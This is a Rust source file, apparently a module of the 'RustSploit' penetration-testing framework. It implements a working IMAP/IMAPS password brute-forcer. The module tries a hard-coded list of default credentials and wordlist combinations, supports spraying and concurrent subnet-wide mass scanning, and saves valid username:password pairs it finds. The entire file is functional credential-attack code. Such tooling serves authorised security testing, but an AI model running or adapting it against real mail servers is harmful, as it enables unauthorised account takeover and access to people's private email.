use anyhow::{Context, Result, anyhow};
use colored::*;
use native_tls::TlsConnector;
use std::io::Write;
use std::net::IpAddr;
use std::time::Duration;

use crate::module::{Finding, FindingKind, ModuleCtx, ModuleOutcome};
use crate::utils::{
    BruteforceConfig, LoginResult, SubnetScanConfig, generate_combos_mode, is_subnet_target,
    load_credential_file, parse_combo_mode, run_bruteforce, run_subnet_bruteforce,
};
use crate::utils::{
    cfg_prompt_default, cfg_prompt_existing_file, cfg_prompt_int_range, cfg_prompt_output_file,
    cfg_prompt_yes_no, get_filename_in_current_dir, load_lines,
};

// ============================================================================
// Constants
// ============================================================================

const DEFAULT_IMAP_PORT: u16 = 143;
const DEFAULT_IMAPS_PORT: u16 = 993;

const DEFAULT_CREDENTIALS: &[(&str, &str)] = &[
    ("admin", "admin"),
    ("admin", "password"),
    ("admin", "123456"),
    ("admin", ""),
    ("root", "root"),
    ("root", "password"),
    ("user", "user"),
    ("user", "password"),
    ("test", "test"),
    ("guest", "guest"),
    ("info", "info"),
    ("mail", "mail"),
    ("postmaster", "postmaster"),
];

pub fn info() -> crate::module_info::ModuleInfo {
    crate::module_info::ModuleInfo {
        name: "IMAP Brute Force".to_string(),
        description: "Brute-force IMAP authentication using raw TCP protocol with TLS/IMAPS \
            support. Sends IMAP LOGIN commands, handles greeting banners, and supports \
            default credential testing, combo mode, concurrent connections, and subnet/mass \
            scanning."
            .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec!["https://datatracker.ietf.org/doc/html/rfc3501".to_string()],
        disclosure_date: None,
        rank: crate::module_info::ModuleRank::Normal,
        default_port: Some(143),
    }
}

// ============================================================================
// Error Classification
// ============================================================================

#[derive(Debug, Clone, PartialEq)]
enum ImapErrorType {
    AuthenticationFailed,
    ConnectionRefused,
    ConnectionTimeout,
    TlsError,
    ProtocolError,
    Unknown,
}

/// Read from `stream` until a CRLF is seen (or the buffer fills / the socket
/// times out), returning the number of bytes written into `buf`. TCP does not
/// preserve message boundaries, so a single `read()` can return a partial IMAP
/// reply — looping is what makes the banner/response checks reliable.
fn read_imap_reply(stream: &mut dyn std::io::Read, buf: &mut [u8]) -> std::io::Result<usize> {
    let mut total = 0usize;
    while total < buf.len() {
        let n = stream.read(&mut buf[total..])?;
        if n == 0 {
            break;
        }
        total += n;
        if buf[..total].windows(2).any(|w| w == b"\r\n") || buf[..total].ends_with(b"\n") {
            break;
        }
    }
    Ok(total)
}

impl ImapErrorType {
    fn classify_error(msg: &str) -> Self {
        let lower = msg.to_lowercase();
        if lower.contains("authentication")
            || lower.contains("login")
            || lower.contains("invalid credential")
            || lower.contains("a001 no")
        {
            Self::AuthenticationFailed
        } else if lower.contains("refused")
            || lower.contains("reset")
            || lower.contains("broken pipe")
        {
            Self::ConnectionRefused
        } else if lower.contains("timeout")
            || lower.contains("timed out")
            || lower.contains("deadline")
        {
            Self::ConnectionTimeout
        } else if lower.contains("tls")
            || lower.contains("ssl")
            || lower.contains("certificate")
            || lower.contains("handshake")
        {
            Self::TlsError
        } else if lower.contains("protocol")
            || lower.contains("unexpected")
            || lower.contains("banner")
        {
            Self::ProtocolError
        } else {
            Self::Unknown
        }
    }

    fn is_retryable(&self) -> bool {
        matches!(
            self,
            Self::ConnectionRefused | Self::ConnectionTimeout | Self::Unknown
        )
    }

    fn description(&self) -> &'static str {
        match self {
            Self::AuthenticationFailed => "Authentication failed",
            Self::ConnectionRefused => "Connection refused/reset",
            Self::ConnectionTimeout => "Connection timed out",
            Self::TlsError => "TLS/SSL error",
            Self::ProtocolError => "Protocol error",
            Self::Unknown => "Unknown error",
        }
    }
}

#[derive(Debug)]
struct ImapError {
    error_type: ImapErrorType,
    message: String,
}

impl std::fmt::Display for ImapError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "[{}] {}", self.error_type.description(), self.message)
    }
}

impl std::error::Error for ImapError {}

impl ImapError {
    fn from_anyhow(err: anyhow::Error) -> Self {
        let msg = err.to_string();
        let error_type = ImapErrorType::classify_error(&msg);
        Self {
            error_type,
            message: msg,
        }
    }
}

// ============================================================================
// Module Entry Point
// ============================================================================

pub async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let target = ctx
        .target
        .as_single()
        .context("imap_bruteforce requires a single-host target")?;
    crate::mprintln!(
        "\n{}",
        "=== IMAP Bruteforce Module (RustSploit) ===".bold().cyan()
    );
    crate::mprintln!();

    // --- Subnet Scan Mode ---
    if is_subnet_target(target) {
        crate::mprintln!("{}", format!("[*] Target: {} (Subnet Scan)", target).cyan());

        let use_tls = cfg_prompt_yes_no("use_tls", "Use TLS/IMAPS?", false).await?;
        let default_port = if use_tls {
            DEFAULT_IMAPS_PORT
        } else {
            DEFAULT_IMAP_PORT
        };
        let port =
            cfg_prompt_int_range("port", "Port", default_port as i64, 1, 65535).await? as u16;
        let usernames_file =
            cfg_prompt_existing_file("username_wordlist", "Username wordlist").await?;
        let passwords_file =
            cfg_prompt_existing_file("password_wordlist", "Password wordlist").await?;
        let users = load_lines(&usernames_file)?;
        let passes = load_lines(&passwords_file)?;
        if users.is_empty() {
            return Err(anyhow!("User list empty"));
        }
        if passes.is_empty() {
            return Err(anyhow!("Pass list empty"));
        }

        let concurrency = cfg_prompt_int_range("concurrency", "Max concurrent hosts", 50, 1, 10000)
            .await? as usize;
        let verbose = cfg_prompt_yes_no("verbose", "Verbose mode?", false).await?;
        let output_file = cfg_prompt_output_file(
            "output_file",
            "Output result file",
            "imap_subnet_results.txt",
        )
        .await?;

        let connection_timeout: u64 = 5;

        let limiter = ctx.limiter.clone();
        let module_path = ctx.module_path.clone();
        let hits = run_subnet_bruteforce(
            target,
            port,
            users,
            passes,
            &SubnetScanConfig {
                concurrency,
                verbose,
                output_file,
                service_name: "imap",
                jitter_ms: 50,
                source_module: "creds/generic/imap_bruteforce",
                skip_tcp_check: false,
                state_file: None,
            },
            move |ip: IpAddr, port: u16, user: String, pass: String| {
                let limiter = limiter.clone();
                let module_path = module_path.clone();
                async move {
                    let target_str = ip.to_string();
                    limiter.acquire(&module_path, &target_str).await;
                    let res = tokio::task::spawn_blocking(move || {
                        attempt_imap_login(
                            &target_str,
                            port,
                            &user,
                            &pass,
                            use_tls,
                            connection_timeout,
                        )
                    })
                    .await;
                    match res {
                        Ok(Ok(true)) => LoginResult::Success,
                        Ok(Ok(false)) => LoginResult::AuthFailed,
                        Ok(Err(e)) => {
                            // Retry back-off is the engine's job (it applies an
                            // exponential+jitter delay before its own retries);
                            // a constant 500ms sleep here only duplicated it.
                            let retryable = e.error_type.is_retryable();
                            LoginResult::Error {
                                message: e.message,
                                retryable,
                            }
                        }
                        Err(e) => LoginResult::Error {
                            message: format!("Task panic: {}", e),
                            retryable: false,
                        },
                    }
                }
            },
        )
        .await?;
        let mut outcome = ModuleOutcome::ok();
        for (host, user, pass) in &hits {
            outcome.findings.push(Finding {
                target: host.clone(),
                kind: FindingKind::Credential,
                message: format!("Valid IMAP credentials found: {}:{}", user, pass),
                data: Some(serde_json::json!({
                    "username": user,
                    "password": pass,
                    "service": "imap",
                    "port": port,
                })),
            });
        }
        return Ok(outcome);
    }

    // --- Single Target Mode ---
    let mut outcome = ModuleOutcome::ok();
    let use_tls = cfg_prompt_yes_no("use_tls", "Use TLS/IMAPS?", false).await?;
    let default_port = if use_tls {
        DEFAULT_IMAPS_PORT
    } else {
        DEFAULT_IMAP_PORT
    };
    let port = cfg_prompt_int_range("port", "Port", default_port as i64, 1, 65535).await? as u16;

    let use_defaults =
        cfg_prompt_yes_no("use_defaults", "Try default credentials first?", true).await?;

    let usernames_file =
        if cfg_prompt_yes_no("use_username_wordlist", "Use username wordlist?", true).await? {
            Some(cfg_prompt_existing_file("username_wordlist", "Username wordlist").await?)
        } else {
            None
        };

    let passwords_file =
        if cfg_prompt_yes_no("use_password_wordlist", "Use password wordlist?", true).await? {
            Some(cfg_prompt_existing_file("password_wordlist", "Password wordlist").await?)
        } else {
            None
        };

    if !use_defaults && usernames_file.is_none() && passwords_file.is_none() {
        return Err(anyhow!(
            "At least one wordlist or default credentials must be enabled"
        ));
    }

    let concurrency =
        cfg_prompt_int_range("concurrency", "Max concurrent tasks", 10, 1, 256).await? as usize;
    let connection_timeout =
        cfg_prompt_int_range("timeout", "Connection timeout (seconds)", 5, 1, 60).await? as u64;
    let retry_on_error =
        cfg_prompt_yes_no("retry_on_error", "Retry on connection errors?", true).await?;
    let max_retries = if retry_on_error {
        cfg_prompt_int_range("max_retries", "Max retries per attempt", 2, 1, 10).await? as usize
    } else {
        0
    };
    let stop_on_success =
        cfg_prompt_yes_no("stop_on_success", "Stop on first success?", true).await?;
    let save_results = cfg_prompt_yes_no("save_results", "Save results to file?", true).await?;
    let save_path = if save_results {
        Some(cfg_prompt_output_file("output_file", "Output file", "imap_brute_results.txt").await?)
    } else {
        None
    };
    let verbose = cfg_prompt_yes_no("verbose", "Verbose mode?", false).await?;
    let combo_input =
        cfg_prompt_default("combo_mode", "Combo mode (linear/combo/spray)", "combo").await?;

    crate::mprintln!(
        "\n{}",
        format!("[*] Starting brute-force on {}:{}", target, port).cyan()
    );

    // Load wordlists
    let mut usernames = Vec::new();
    if let Some(ref file) = usernames_file {
        usernames = load_lines(file)?;
        if usernames.is_empty() {
            crate::mprintln!("{}", "[!] Username wordlist is empty.".yellow());
        } else {
            crate::mprintln!(
                "{}",
                format!("[*] Loaded {} usernames", usernames.len()).green()
            );
        }
    }

    let mut passwords = Vec::new();
    if let Some(ref file) = passwords_file {
        passwords = load_lines(file)?;
        if passwords.is_empty() {
            crate::mprintln!("{}", "[!] Password wordlist is empty.".yellow());
        } else {
            crate::mprintln!(
                "{}",
                format!("[*] Loaded {} passwords", passwords.len()).green()
            );
        }
    }

    // Add default credentials if requested
    if use_defaults {
        for (user, pass) in DEFAULT_CREDENTIALS {
            if !usernames.contains(&user.to_string()) {
                usernames.push(user.to_string());
            }
            if !passwords.contains(&pass.to_string()) {
                passwords.push(pass.to_string());
            }
        }
        crate::mprintln!(
            "{}",
            format!(
                "[*] Added {} default credentials",
                DEFAULT_CREDENTIALS.len()
            )
            .green()
        );
    }

    if usernames.is_empty() {
        return Err(anyhow!("No usernames available"));
    }
    if passwords.is_empty() {
        return Err(anyhow!("No passwords available"));
    }

    let mut combos = generate_combos_mode(&usernames, &passwords, parse_combo_mode(&combo_input));
    if cfg_prompt_yes_no(
        "cred_file",
        "Load additional user:pass combos from file?",
        false,
    )
    .await?
    {
        let cred_path =
            cfg_prompt_existing_file("cred_file_path", "Credential file (user:pass per line)")
                .await?;
        combos.extend(load_credential_file(&cred_path)?);
    }

    let limiter = ctx.limiter.clone();
    let module_path = ctx.module_path.clone();
    let try_login = move |t: String, p: u16, user: String, pass: String| {
        let limiter = limiter.clone();
        let module_path = module_path.clone();
        async move {
            limiter.acquire(&module_path, &t).await;
            let res = tokio::task::spawn_blocking(move || {
                attempt_imap_login(&t, p, &user, &pass, use_tls, connection_timeout)
            })
            .await;
            match res {
                Ok(Ok(true)) => LoginResult::Success,
                Ok(Ok(false)) => LoginResult::AuthFailed,
                Ok(Err(e)) => {
                    // Retry back-off is the engine's job (exponential + jitter);
                    // a constant 500ms sleep here only duplicated it.
                    let retryable = e.error_type.is_retryable();
                    LoginResult::Error {
                        message: e.message,
                        retryable,
                    }
                }
                Err(e) => LoginResult::Error {
                    message: format!("Task panic: {}", e),
                    retryable: false,
                },
            }
        }
    };

    let result = run_bruteforce(
        &BruteforceConfig {
            target: target.to_string(),
            port,
            concurrency,
            stop_on_success,
            verbose,
            delay_ms: 0,
            max_retries,
            service_name: "imap",
            jitter_ms: 50,
            source_module: "creds/generic/imap_bruteforce",
        },
        combos,
        try_login,
    )
    .await?;

    result.print_found();
    if let Some(ref path) = save_path {
        result.save_to_file(path)?;
    }

    // Unknown / errored attempts
    if !result.errors.is_empty() {
        crate::mprintln!(
            "{}",
            format!(
                "[?] Collected {} unknown/errored IMAP responses.",
                result.errors.len()
            )
            .yellow()
            .bold()
        );
        if cfg_prompt_yes_no(
            "save_unknown_responses",
            "Save unknown responses to file?",
            true,
        )
        .await?
        {
            let default_name = "imap_unknown_responses.txt";
            let fname = cfg_prompt_output_file(
                "unknown_responses_file",
                "What should the unknown results be saved as?",
                default_name,
            )
            .await?;
            let filename = get_filename_in_current_dir(&fname);
            use std::os::unix::fs::OpenOptionsExt;
            let mut opts = std::fs::OpenOptions::new();
            opts.write(true).create(true).truncate(true);
            opts.mode(0o600);
            match opts.open(&filename) {
                Ok(mut file) => {
                    writeln!(
                        file,
                        "# IMAP Bruteforce Unknown/Errored Responses (host,user,pass,error)"
                    )?;
                    for (host, user, pass, msg) in &result.errors {
                        writeln!(file, "{} -> {}:{} - {}", host, user, pass, msg)?;
                    }
                    file.flush()?;
                    crate::mprintln!(
                        "{}",
                        format!("[+] Unknown responses saved to '{}'", filename.display()).green()
                    );
                }
                Err(e) => {
                    crate::mprintln!(
                        "{}",
                        format!(
                            "[!] Could not create unknown response file '{}': {}",
                            filename.display(),
                            e
                        )
                        .red()
                    );
                }
            }
        }
    }

    for (host, user, pass) in &result.found {
        outcome.findings.push(Finding {
            target: host.clone(),
            kind: FindingKind::Credential,
            message: format!("Valid IMAP credentials found: {}:{}", user, pass),
            data: Some(serde_json::json!({
                "username": user,
                "password": pass,
                "service": "imap",
                "port": port,
            })),
        });
    }
    Ok(outcome)
}

// ============================================================================
// IMAP Protocol Functions
// ============================================================================

/// Attempt IMAP LOGIN authentication.
/// Connects, reads the greeting banner (* OK ...), sends LOGIN command,
/// and checks for A001 OK (success) or A001 NO (failure).
/// Returns Ok(true) on success, Ok(false) on auth rejection, Err on connection issues.
fn attempt_imap_login(
    target: &str,
    port: u16,
    user: &str,
    pass: &str,
    use_tls: bool,
    timeout_secs: u64,
) -> std::result::Result<bool, ImapError> {
    let addr = crate::utils::network::format_host_port(target, port);
    let timeout = Duration::from_secs(timeout_secs);

    // CRLF injection guard: even inside a quoted IMAP string, CR/LF breaks
    // out of the LOGIN line and injects a new command.
    if user.contains(['\r', '\n']) || pass.contains(['\r', '\n']) {
        return Err(ImapError {
            error_type: ImapErrorType::ProtocolError,
            message: "credential contains CR/LF — rejected (protocol injection guard)".to_string(),
        });
    }
    // IMAP LOGIN command: escape backslashes and quotes per RFC 3501 Section 9
    let escaped_user = user.replace('\\', "\\\\").replace('"', "\\\"");
    let escaped_pass = pass.replace('\\', "\\\\").replace('"', "\\\"");
    let login_cmd = format!("A001 LOGIN \"{}\" \"{}\"\r\n", escaped_user, escaped_pass);

    if use_tls {
        let connector = TlsConnector::builder()
            .danger_accept_invalid_certs(!crate::utils::network::get_global_strict_tls())
            .build()
            .map_err(|e| ImapError {
                error_type: ImapErrorType::TlsError,
                message: e.to_string(),
            })?;

        let socket_addr = std::net::ToSocketAddrs::to_socket_addrs(&addr)
            .map_err(|e| ImapError::from_anyhow(e.into()))?
            .next()
            .ok_or_else(|| ImapError {
                error_type: ImapErrorType::ConnectionRefused,
                message: "Resolution failed".to_string(),
            })?;

        let stream = crate::utils::blocking_tcp_connect(&socket_addr, timeout)
            .map_err(|e| ImapError::from_anyhow(e.into()))?;
        if let Err(e) = stream.set_nodelay(true) {
            crate::meprintln!("[!] Socket option error: {}", e);
        }
        stream
            .set_read_timeout(Some(timeout))
            .map_err(|e| ImapError::from_anyhow(e.into()))?;
        stream
            .set_write_timeout(Some(timeout))
            .map_err(|e| ImapError::from_anyhow(e.into()))?;

        let mut stream = connector.connect(target, stream).map_err(|e| ImapError {
            error_type: ImapErrorType::TlsError,
            message: e.to_string(),
        })?;

        // Read IMAP greeting banner — loop to a full CRLF so a greeting split
        // across TCP segments is not misread as a protocol error.
        let mut buffer = [0u8; 2048];
        let n = read_imap_reply(&mut stream, &mut buffer)
            .map_err(|e| ImapError::from_anyhow(anyhow::anyhow!("IMAP banner: {e}")))?;
        if n == 0 {
            return Err(ImapError {
                error_type: ImapErrorType::ConnectionRefused,
                message: "server closed the connection before the greeting".to_string(),
            });
        }
        let banner = String::from_utf8_lossy(&buffer[..n]);
        if !banner.contains("* OK") && !banner.contains("* PREAUTH") {
            return Err(ImapError {
                error_type: ImapErrorType::ProtocolError,
                message: format!("Unexpected IMAP banner: {}", banner.trim()),
            });
        }

        // Send LOGIN command
        stream
            .write_all(login_cmd.as_bytes())
            .map_err(|e| ImapError::from_anyhow(e.into()))?;

        let n = read_imap_reply(&mut stream, &mut buffer)
            .map_err(|e| ImapError::from_anyhow(anyhow::anyhow!("IMAP LOGIN response: {e}")))?;
        if n == 0 {
            return Err(ImapError {
                error_type: ImapErrorType::ConnectionRefused,
                message: "server closed the connection during LOGIN".to_string(),
            });
        }
        let response = String::from_utf8_lossy(&buffer[..n]);

        if response.contains("A001 OK") {
            // Clean logout
            if let Err(e) = stream.write_all(b"A002 LOGOUT\r\n") {
                crate::meprintln!("[!] IMAP LOGOUT write error: {}", e);
            }
            return Ok(true);
        }
        // `A001 NO` is the definitive rejection. `A001 BAD` (RFC 3501 §7.1.3)
        // means the COMMAND was malformed/refused — not that the password was
        // wrong — so report it as a protocol error instead of a verdict.
        if response.contains("A001 NO") {
            return Ok(false);
        }
        if response.contains("A001 BAD") {
            return Err(ImapError {
                error_type: ImapErrorType::ProtocolError,
                message: format!("server rejected the LOGIN command: {}", response.trim()),
            });
        }

        Err(ImapError {
            error_type: ImapErrorType::ProtocolError,
            message: format!("Unexpected LOGIN response: {}", response.trim()),
        })
    } else {
        // Plaintext IMAP connection
        let socket_addr = std::net::ToSocketAddrs::to_socket_addrs(&addr)
            .map_err(|e| ImapError::from_anyhow(e.into()))?
            .next()
            .ok_or_else(|| ImapError {
                error_type: ImapErrorType::ConnectionRefused,
                message: "Resolution failed".to_string(),
            })?;

        let mut stream = crate::utils::blocking_tcp_connect(&socket_addr, timeout)
            .map_err(|e| ImapError::from_anyhow(e.into()))?;
        if let Err(e) = stream.set_nodelay(true) {
            crate::meprintln!("[!] Socket option error: {}", e);
        }
        stream
            .set_read_timeout(Some(timeout))
            .map_err(|e| ImapError::from_anyhow(e.into()))?;
        stream
            .set_write_timeout(Some(timeout))
            .map_err(|e| ImapError::from_anyhow(e.into()))?;

        // Read IMAP greeting banner — loop to a full CRLF so a greeting split
        // across TCP segments is not misread as a protocol error.
        let mut buffer = [0u8; 2048];
        let n = read_imap_reply(&mut stream, &mut buffer)
            .map_err(|e| ImapError::from_anyhow(anyhow::anyhow!("IMAP banner: {e}")))?;
        if n == 0 {
            return Err(ImapError {
                error_type: ImapErrorType::ConnectionRefused,
                message: "server closed the connection before the greeting".to_string(),
            });
        }
        let banner = String::from_utf8_lossy(&buffer[..n]);
        if !banner.contains("* OK") && !banner.contains("* PREAUTH") {
            return Err(ImapError {
                error_type: ImapErrorType::ProtocolError,
                message: format!("Unexpected IMAP banner: {}", banner.trim()),
            });
        }

        // Send LOGIN command
        stream
            .write_all(login_cmd.as_bytes())
            .map_err(|e| ImapError::from_anyhow(e.into()))?;

        let n = read_imap_reply(&mut stream, &mut buffer)
            .map_err(|e| ImapError::from_anyhow(anyhow::anyhow!("IMAP LOGIN response: {e}")))?;
        if n == 0 {
            return Err(ImapError {
                error_type: ImapErrorType::ConnectionRefused,
                message: "server closed the connection during LOGIN".to_string(),
            });
        }
        let response = String::from_utf8_lossy(&buffer[..n]);

        if response.contains("A001 OK") {
            // Clean logout
            if let Err(e) = stream.write_all(b"A002 LOGOUT\r\n") {
                crate::meprintln!("[!] IMAP LOGOUT write error: {}", e);
            }
            return Ok(true);
        }
        // `A001 NO` is the definitive rejection. `A001 BAD` (RFC 3501 §7.1.3)
        // means the COMMAND was malformed/refused — not that the password was
        // wrong — so report it as a protocol error instead of a verdict.
        if response.contains("A001 NO") {
            return Ok(false);
        }
        if response.contains("A001 BAD") {
            return Err(ImapError {
                error_type: ImapErrorType::ProtocolError,
                message: format!("server rejected the LOGIN command: {}", response.trim()),
            });
        }

        Err(ImapError {
            error_type: ImapErrorType::ProtocolError,
            message: format!("Unexpected LOGIN response: {}", response.trim()),
        })
    }
}

/// Pre-flight validation: wordlist/credential-file paths and port values
/// that are already resolved (globals / API custom_prompts) are checked once,
/// so a bad option fails the run here instead of once per host.
async fn imap_bruteforce_pre_check(ctx: &crate::module::ModuleCtx) -> anyhow::Result<()> {
    crate::utils::precheck::validate_common(ctx).await
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/imap_bruteforce",
    native,
    pre_check = imap_bruteforce_pre_check
);
